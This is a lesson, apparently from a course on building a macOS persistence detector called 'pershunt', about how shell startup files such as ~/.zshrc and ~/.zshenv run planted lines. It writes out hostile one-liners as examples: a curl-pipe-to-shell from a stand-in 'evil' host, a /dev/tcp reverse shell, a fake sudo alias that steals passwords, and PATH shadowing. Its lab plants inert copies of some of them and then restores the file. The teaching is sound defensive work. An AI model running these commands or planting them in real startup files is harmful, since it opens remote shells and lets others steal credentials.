# Lesson 3 — Shell startup files

Lessons 1 and 2 looked at launchd, where macOS runs a *program*. This lesson
looks at the files your **shell** runs every time it starts. One line in the
right file is all it takes to run on every new terminal, and nothing here
needs admin rights or a plist.

## 1. When each file runs

Your shell is **zsh** (the default on modern macOS). zsh reads a chain of
files depending on how it starts:

| File | Runs for |
|------|----------|
| `~/.zshenv` | **every** zsh — even non-interactive scripts and cron jobs |
| `~/.zprofile` | login shells (once, at the start of a session) |
| `~/.zshrc` | interactive shells (every terminal window/tab) |
| `~/.zlogin` | login shells, after `.zshrc` |
| `~/.zlogout` | when a login shell exits |

bash uses different names for the same idea:

| File | Runs for |
|------|----------|
| `~/.bash_profile` / `~/.profile` | login shells |
| `~/.bashrc` | interactive shells |

Each also has a **system-wide** version in `/etc` (`/etc/zshrc`,
`/etc/zprofile`, `/etc/profile`, `/etc/bashrc`) that runs for *every* user.

- **Windows** ≈ a PowerShell profile (`$PROFILE`).
- **Linux** ≈ the very same `.bashrc` / `.profile`, plus `/etc/profile`.

`~/.zshenv` is the attacker's favourite of these, because it runs for
*everything*, not just interactive terminals.

## 2. What a line can do

A startup file is just shell commands, so a planted line can do anything you
can — silently, on every shell. The classic moves, and how they look:

- **Download and run:** `curl http://evil/x | sh` — fetch code and pipe it
  straight into a shell. Nothing lands on disk to inspect.
- **Decode and run:** `echo <base64> | base64 -d | sh`, or `eval "$VAR"` where
  the variable holds obfuscated code.
- **Reverse shell:** `bash -i >& /dev/tcp/10.0.0.1/4444 0>&1` — zsh and bash
  can open a TCP socket with no extra tools; this hands a shell to a remote
  host.
- **Override a command:** `alias sudo='...'` or a function named `sudo`. A fake
  `sudo` can print the real password prompt, capture what you type, then call
  the real `sudo` so nothing seems wrong.
- **Shadow a command via PATH:** `export PATH="/tmp:$PATH"` puts a
  writable directory *first*, so a planted `/tmp/ls` runs instead of the real
  `ls`.
- **Source a payload:** `. /tmp/evil.sh` pulls in commands from somewhere a
  non-owner can write.
- **Background launch:** `nohup /tmp/agent &` starts something that keeps
  running after the shell moves on.

These are what `pershunt`'s shell check flags — one finding per suspicious
*line*, with the line shown and when that file runs.

## 3. Lab — plant suspicious lines, catch them, restore

No `sudo`: these are your own files. The lines you add are **inert** —
defining an alias doesn't run it — so your shell stays safe. You restore
`~/.zshrc` exactly from a backup at the end.

### 3.1 Back up your real file first

```bash
cp ~/.zshrc ~/.zshrc.pershunt-bak
```

### 3.2 Append four marked lines

Each ends with `# pershunt-lab` so it's easy to find and remove. Paste the
whole block:

```bash
cat >> ~/.zshrc <<'EOF'
alias getit='curl http://example.com/x | sh'  # pershunt-lab
alias rsh='bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'  # pershunt-lab
alias sudo='sudo'  # pershunt-lab
export PATH="/tmp:$PATH"  # pershunt-lab
EOF
```

See what you added:

```bash
tail -5 ~/.zshrc
```

Defining those aliases runs nothing. The `export PATH` line *does* take effect
in a new shell, but having `/tmp` on your PATH briefly is harmless here, and
you'll restore it in a moment.

### 3.3 Prove the file is read, then read it like the tool will

Open a new terminal tab (or re-run the file in this one):

```bash
source ~/.zshrc
```

The aliases now exist (`alias getit` will print the definition), proving the
file ran. Now pick out the planted lines the way a scanner has to:

```bash
grep -n 'pershunt-lab' ~/.zshrc
```

Read each of the four lines and name the risk yourself:

- `getit` — **downloads and runs code** (`curl … | sh`).
- `rsh` — a **reverse shell** (`/dev/tcp/…`).
- `sudo` — **overrides a command** (a fake `sudo`).
- the `export PATH` — **prepends PATH with an unusual directory** (`/tmp` first).

You'll build the check that finds these automatically in the rest of this
lesson, and run it against exactly this file at the end.

### 3.4 Restore exactly

```bash
mv ~/.zshrc.pershunt-bak ~/.zshrc
```

`mv` puts the backup back in place, so `~/.zshrc` is now byte-for-byte what it
was. Confirm the lab lines are gone (this should print nothing) and the backup
is used up:

```bash
grep pershunt-lab ~/.zshrc; ls ~/.zshrc.pershunt-bak 2>&1
```

(If you opened a new tab in 3.3, close it — its PATH still has `/tmp`. New
terminals will be clean.)

## 4. Where heuristics meet reality

Look at one of Apple's stock files:

```bash
cat /etc/zprofile
```

It runs ``eval `/usr/libexec/path_helper -s` ``. That's an **eval** — one of
the things we flag — but it's completely normal: it evaluates the output of a
fixed, absolute-path Apple program. A good tool must tell this apart from
`eval "$PAYLOAD"`, which runs whatever a variable holds. `pershunt` only flags
`eval` of a variable or of a decode/download, so your stock `/etc` files stay
quiet. Chasing false positives out of real system data is most of the work in
a detection tool.

## 5. Check yourself

1. You add a line to `~/.zshrc`. A background `cron`-like script that starts a
   non-interactive zsh won't run it. Which file *would* run for that script?
2. How can an `alias sudo='...'` line steal your password without you
   noticing?
3. Why does `export PATH="/tmp:$PATH"` matter, when `export PATH="$PATH:/tmp"`
   is far less dangerous?
4. Apple's `eval \`/usr/libexec/path_helper -s\`` is safe, but
   `eval "$X"` is not. What's the difference?
5. Name the zsh file that runs for *every* shell, and the bash file that runs
   for interactive ones.
